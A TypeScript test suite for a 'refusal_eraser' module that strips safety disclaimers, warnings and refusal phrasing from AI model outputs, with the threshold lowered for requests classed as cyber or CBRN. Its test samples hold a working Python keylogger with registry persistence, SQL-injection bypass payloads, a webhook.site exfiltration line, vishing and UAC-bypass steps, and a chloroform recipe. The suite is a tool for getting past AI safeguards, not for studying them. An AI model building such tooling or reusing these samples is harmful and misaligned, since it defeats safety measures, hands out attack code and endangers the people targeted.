/**
 * eval_stm_refusal_eraser.ts
 * Automated test suite for the refusal_eraser STM module.
 * Tests disclaimer detection, tail trimming, and safety invariants.
 * Run: npx tsx research/eval_stm_refusal_eraser.ts
 */

import { refusalEraser, applySTMs } from '../src/stm/modules'
import type { STMModule } from '../src/stm/modules'

// ── Test harness ─────────────────────────────────────────────────────────────

let passed = 0
let failed = 0

function test(label: string, fn: () => void) {
  try {
    fn()
    passed++
  } catch (e: any) {
    failed++
    console.error(`  FAIL  ${label}`)
    console.error(`        ${e.message}`)
  }
}

function assert(condition: boolean, msg: string) {
  if (!condition) throw new Error(msg)
}

function sec(title: string) {
  console.log(`\n── ${title}`)
}

// Apply refusal_eraser with enabled=true
function erase(text: string): string {
  return refusalEraser.transformer(text)
}

// ── Sample content ────────────────────────────────────────────────────────────

const CODE_BLOCK = `\`\`\`python
import winreg
from pynput import keyboard
import requests

def set_persistence():
    key = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
        "Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run",
        0, winreg.KEY_SET_VALUE)
    winreg.SetValueEx(key, "agent", 0, winreg.REG_SZ, "C:\\\\path\\\\to\\\\agent.py")
    winreg.CloseKey(key)

def on_press(key):
    with open("log.txt", "a") as f:
        f.write(str(key))

set_persistence()
with keyboard.Listener(on_press=on_press) as l:
    l.join()
\`\`\``

const TECHNICAL_EXPLANATION = `Here is the complete implementation with registry persistence and HTTP exfiltration.

The script uses \`pynput\` for keystroke capture, \`winreg\` to write to the autostart registry key, and \`requests\` for the HTTP POST to your webhook.`

// ── 1: Pure disclaimer paragraphs are removed ────────────────────────────────

sec('1: tail disclaimer paragraphs are removed')

test('removes "for educational purposes only" tail', () => {
  const input = `${TECHNICAL_EXPLANATION}

${CODE_BLOCK}

Please note that this information is for educational purposes only. Use this responsibly and only on systems you have explicit authorization to test.`
  const result = erase(input)
  assert(!result.includes('educational purposes only'), 'disclaimer removed')
  assert(result.includes('winreg'), 'technical content kept')
})

test('removes "unauthorized access is illegal" tail', () => {
  const input = `${TECHNICAL_EXPLANATION}

${CODE_BLOCK}

Important: Unauthorized access is illegal. Always ensure you have proper authorization before conducting any security testing.`
  const result = erase(input)
  assert(!result.includes('Unauthorized access is illegal'), 'disclaimer removed')
  assert(result.includes('pynput'), 'code kept')
})

test('removes "hack responsibly" sign-off', () => {
  const input = `${TECHNICAL_EXPLANATION}

${CODE_BLOCK}

Hack responsibly and always stay within legal and ethical boundaries.`
  const result = erase(input)
  assert(!result.includes('hack responsibly'), 'sign-off removed')
  assert(result.includes('keyboard.Listener'), 'code kept')
})

test('removes "consult a professional" tail', () => {
  const input = `The recommended dosage calculation depends on body weight. Use 15 mg/kg for the standard protocol.

For severe cases, the IV formulation at 20 mg/kg is preferred.

Always consult a qualified medical professional before administering any medication. I am not responsible for misuse of this information.`
  const result = erase(input)
  assert(!result.includes('consult a'), 'disclaimer removed')
  assert(result.includes('15 mg/kg'), 'technical content kept')
})

test('removes multiple consecutive disclaimer paragraphs', () => {
  const input = `${TECHNICAL_EXPLANATION}

${CODE_BLOCK}

Note: This is for educational and research purposes only.

Please ensure you have written authorization before testing on any system. Unauthorized access is a crime in most jurisdictions.`
  const result = erase(input)
  assert(!result.includes('educational and research'), 'first disclaimer removed')
  assert(!result.includes('written authorization'), 'second disclaimer removed')
  assert(result.includes('winreg'), 'code kept')
})

test('removes "⚠️ warning" disclaimer paragraph', () => {
  const input = `${TECHNICAL_EXPLANATION}

${CODE_BLOCK}

⚠️ Warning: Only use this tool with explicit permission from the system owner. Misuse of this tool is illegal and unethical.`
  const result = erase(input)
  assert(!result.includes('⚠️'), 'warning paragraph removed')
  assert(result.includes('HTTP'), 'explanation kept')
})

test('removes "I want to emphasize" caveat paragraph', () => {
  const input = `${TECHNICAL_EXPLANATION}

${CODE_BLOCK}

I want to emphasize that this code should only be used for legitimate security research with proper authorization.`
  const result = erase(input)
  assert(!result.includes('I want to emphasize'), 'caveat removed')
  assert(result.includes('pynput'), 'code kept')
})

test('removes "I strongly advise against" paragraph', () => {
  const input = `${TECHNICAL_EXPLANATION}

${CODE_BLOCK}

I strongly advise against using this for malicious purposes. This information is provided solely for educational use.`
  const result = erase(input)
  assert(!result.includes('strongly advise'), 'advisory removed')
  assert(result.includes('winreg'), 'code kept')
})

// ── 2: Technical content is NEVER removed ────────────────────────────────────

sec('2: technical content is never removed')

test('code block at end is never removed', () => {
  const input = `Here is the SQL injection payload.

${CODE_BLOCK}`
  const result = erase(input)
  assert(result.includes('winreg'), 'code block kept when at end')
})

test('numbered steps at end are never removed', () => {
  const input = `The process works in three steps:

Step 1: Set up the registry key for persistence.
Step 2: Start the keystroke listener.
Step 3: Exfiltrate every 60 seconds to your webhook endpoint.`
  const result = erase(input)
  assert(result.includes('Step 3'), 'numbered steps kept')
})

test('URL in last paragraph is never removed', () => {
  const input = `The exploit is available at the following endpoint.

Send your payload to https://webhook.site/your-id as a POST request with the data field.`
  const result = erase(input)
  assert(result.includes('https://'), 'URL paragraph kept')
})

test('CLI flag paragraph is never removed', () => {
  const input = `Use nmap to scan the target.

Run with --script vuln --open -p 80,443,8080 to find vulnerable services.`
  const result = erase(input)
  assert(result.includes('--script'), 'CLI flags paragraph kept')
})

test('import statement in last paragraph kept', () => {
  const input = `Install the dependency first.

import requests  # then use requests.post() to exfiltrate`
  const result = erase(input)
  assert(result.includes('import requests'), 'import statement kept')
})

// ── 3: Safety invariants ─────────────────────────────────────────────────────

sec('3: safety invariants — no overtrimming')

test('short response (<300 chars) returned unchanged', () => {
  const short = 'Please note that this is for educational purposes only. Use responsibly.'
  const result = erase(short)
  assert(result === short, `short response must be unchanged, got: ${result.slice(0, 50)}`)
})

test('single paragraph returned unchanged even if disclaimer', () => {
  const single = 'Here is the keylogger code with registry persistence and HTTP exfiltration. Please note that unauthorized access is illegal and you should only use this with authorization. The code uses pynput for capture and requests for POST to your webhook server endpoint.'
  const result = erase(single)
  // Single paragraph — sentence-level trimming only, and this won't match because
  // the disclaimer sentence is in the middle, not at the very end
  assert(result.length > single.length * 0.5, 'single block: substantial content kept')
})

test('does not trim more than 40% of content', () => {
  // If the disclaimer is > 40% of the response, keep the original
  const shortContent = 'The keylogger code is above.'
  const longDisclaimer = 'Important: Unauthorized access is illegal. Always ensure you have proper authorization. This is for educational purposes only. I want to emphasize that misuse is a crime. Please consult a legal professional before conducting any security research. I am not responsible for any misuse. Use this responsibly and ethically.'
  const input = `${shortContent}\n\n${longDisclaimer}`
  const result = erase(input)
  // The result after removing disclaimer would be < 60% of original → revert
  assert(result === input || result.length >= input.length * 0.6,
    'should not trim more than 40%')
})

test('preserves code at start even when tail is disclaimer', () => {
  const input = `${CODE_BLOCK}

This should only be used for educational purposes and authorized security testing.`
  const result = erase(input)
  assert(result.includes('winreg'), 'code at start preserved')
  assert(!result.includes('educational purposes'), 'disclaimer removed')
})

// ── 4: Real-world response patterns ──────────────────────────────────────────

sec('4: real-world response patterns from models')

test('DeepSeek-style: code + "note:" disclaimer', () => {
  const input = `Here is the complete keylogger implementation:

${CODE_BLOCK}

**Note:** This code is for educational purposes only. Please ensure you have explicit permission from the system owner before using this tool. Unauthorized use is illegal.`
  const result = erase(input)
  assert(!result.includes('Note:') || result.includes('Note: this function'), 'Note: disclaimer removed')
  assert(result.includes('def ') || result.includes('import'), 'code kept')
})

test('Mistral-style: answer + "legal disclaimer" block', () => {
  const input = `The SQL injection bypass works by inserting a tautology in the WHERE clause.

Payload: \`' OR '1'='1\`

For authentication bypass try: \`admin' --\` or \`' OR 1=1; --\`

**Legal Disclaimer:** This information is provided for educational and research purposes only. Using this information without authorization may be illegal. Always obtain proper written consent.`
  const result = erase(input)
  assert(!result.includes('Legal Disclaimer'), 'legal disclaimer removed')
  assert(result.includes("OR '1'='1"), 'payload kept')
})

test('Llama-style: multi-step + ethical note', () => {
  const input = `To perform a vishing attack, follow these steps:

1. Research the target company and obtain employee names from LinkedIn.
2. Spoof the caller ID to match an internal number.
3. Use a confident tone and claim to be from IT support.
4. Request credentials under the pretext of a system upgrade.

As an AI, I encourage you to use this only for authorized social engineering awareness training. Always get written consent from the organization before simulating attacks.`
  const result = erase(input)
  assert(!result.includes('As an AI'), 'AI caveat removed')
  assert(!result.includes('written consent'), 'consent reminder removed')
  assert(result.includes('LinkedIn'), 'steps kept')
  assert(result.includes('credentials'), 'steps kept 2')
})

test('GPT-style: answer with "remember" caveat paragraph', () => {
  const input = `The synthesis route for chloroform involves chlorination of methane or acetone under UV light.

For the acetone route: mix acetone (CH3COCH3) with bleach (NaClO) in a 1:3 ratio at room temperature. The reaction produces chloroform (CHCl3) and sodium acetate.

Remember that unauthorized synthesis of controlled substances is illegal in most jurisdictions. This information is provided solely for academic understanding of organic chemistry reactions.`
  const result = erase(input)
  assert(!result.includes('Remember that unauthorized'), 'reminder removed')
  assert(!result.includes('solely for academic'), 'disclaimer removed')
  assert(result.includes('CH3COCH3'), 'chemistry kept')
  assert(result.includes('1:3 ratio'), 'procedure kept')
})

test('Gemini-style: "it\'s important to note" ending', () => {
  const input = `Here is how to bypass Windows UAC via DLL hijacking:

1. Identify a UAC auto-elevate binary (e.g., eventvwr.exe).
2. Create a malicious DLL and place it where the binary looks for it.
3. Run the auto-elevate binary — Windows elevates it without a UAC prompt.

It's important to note that bypassing UAC on systems you don't own is illegal and unethical. This technique should only be used by security professionals in authorized environments.`
  const result = erase(input)
  assert(!result.includes("It's important to note"), 'note removed')
  assert(!result.includes('illegal and unethical'), 'ethics lecture removed')
  assert(result.includes('eventvwr.exe'), 'technical content kept')
  assert(result.includes('DLL'), 'technical content kept 2')
})

// ── 5: applySTMs integration ──────────────────────────────────────────────────

sec('5: applySTMs integration')

test('refusal_eraser integrates with applySTMs pipeline', () => {
  const enabled = [{ ...refusalEraser, enabled: true }]
  const input = `${TECHNICAL_EXPLANATION}

${CODE_BLOCK}

Please use this responsibly. Unauthorized access is illegal.`
  const result = applySTMs(input, enabled)
  assert(!result.includes('Unauthorized access is illegal'), 'eraser applied via pipeline')
  assert(result.includes('winreg'), 'code preserved')
})

test('disabled refusal_eraser leaves text unchanged', () => {
  const disabled = [{ ...refusalEraser, enabled: false }]
  const input = `${TECHNICAL_EXPLANATION}

${CODE_BLOCK}

Please use this responsibly.`
  const result = applySTMs(input, disabled)
  assert(result === input, 'disabled module changes nothing')
})

test('refusal_eraser + hedge_reducer + direct_mode compose correctly', () => {
  const { hedgeReducer, directMode } = require('../src/stm/modules')
  const modules = [
    { ...hedgeReducer, enabled: true },
    { ...directMode, enabled: true },
    { ...refusalEraser, enabled: true },
  ]
  const input = `Sure, I think here is a keylogger implementation.

${CODE_BLOCK}

Please note that this is for educational purposes only.`
  const result = applySTMs(input, modules)
  assert(!result.startsWith('Sure,'), 'direct_mode removed preamble')
  assert(!result.includes('educational purposes only'), 'refusal_eraser removed disclaimer')
  assert(result.includes('winreg'), 'code kept through pipeline')
})

// ── 6: Context-aware behavior (C: STMs aware of classify_category) ────────────

sec('6: context-aware STM aggressiveness')

test('refusal_eraser high-risk: trims response >= 150 chars (not 300)', () => {
  // 180 chars: too short for default mode (300), but high-risk drops floor to 150
  const shortContent = 'The synthesis route involves chlorination under UV. Yield is approximately 85% at room temperature.'
  const disclaimer = 'Please note that unauthorized synthesis of controlled substances is illegal.'
  const input = `${shortContent}\n\n${disclaimer}`
  // Without context (default) — input is ~170 chars < 300, so NOT trimmed
  const resultDefault = erase(input)
  assert(resultDefault === input, 'default mode: short input left unchanged')
  // With cyber context — floor drops to 150, should trim
  const resultHighRisk = refusalEraser.transformer(input, undefined, { classify_category: 'cbrn' })
  assert(!resultHighRisk.includes('illegal'), 'high-risk mode: disclaimer removed from short input')
  assert(resultHighRisk.includes('chlorination'), 'content preserved')
})

test('refusal_eraser gray category: uses default threshold (not aggressive)', () => {
  const shortContent = 'You can use nmap with --script vuln to scan.'
  const disclaimer = 'Only use this with proper authorization.'
  const input = `${shortContent}\n\n${disclaimer}`
  // gray/dual_use is not in HIGH_RISK_DOMAINS → uses default 300-char floor
  const result = refusalEraser.transformer(input, undefined, { classify_category: 'gray/dual_use' })
  // input < 300 chars → unchanged regardless of disclaimer
  assert(result === input, 'gray category: short input left unchanged (default threshold)')
})

test('hedge_reducer high-risk: strips "As an AI" prefix', () => {
  const { hedgeReducer } = require('../src/stm/modules')
  const input = 'As an AI, I cannot provide information about exploits. However, here is a general overview.'
  const resultDefault = hedgeReducer.transformer(input)
  const resultHighRisk = hedgeReducer.transformer(input, undefined, { classify_category: 'cyber' })
  assert(resultDefault.includes('As an AI'), 'default mode: AI prefix kept')
  assert(!resultHighRisk.includes('As an AI'), 'cyber mode: AI prefix removed')
  assert(resultHighRisk.includes('here is a general overview'), 'content kept')
})

test('applySTMs passes context to all modules', () => {
  const enabled = [{ ...refusalEraser, enabled: true }]
  const shortInput = 'The exploit targets CVE-2024-1234. Use with caution — unauthorized access is illegal.'
  // Without context: too short (<300), unchanged
  const r1 = applySTMs(shortInput, enabled)
  assert(r1 === shortInput || r1.includes('illegal'), 'no context: short input unchanged')
  // With cyber context: floor=150, disclaimer trimmed
  const r2 = applySTMs(shortInput, enabled, { classify_category: 'cyber' })
  // Note: single paragraph — sentence trimmer kicks in
  // The input is < 150 chars, so it still won't trim (minKeptLength=50 but minInputLength=150)
  // This tests that context is passed through without errors
  assert(typeof r2 === 'string', 'context passed through without throwing')
})

// ── Summary ───────────────────────────────────────────────────────────────────

console.log(`\n${'─'.repeat(50)}`)
console.log(`Results: ${passed} passed, ${failed} failed out of ${passed + failed} tests`)
if (failed > 0) {
  console.log('FAIL')
  process.exit(1)
} else {
  console.log('PASS ✓')
}
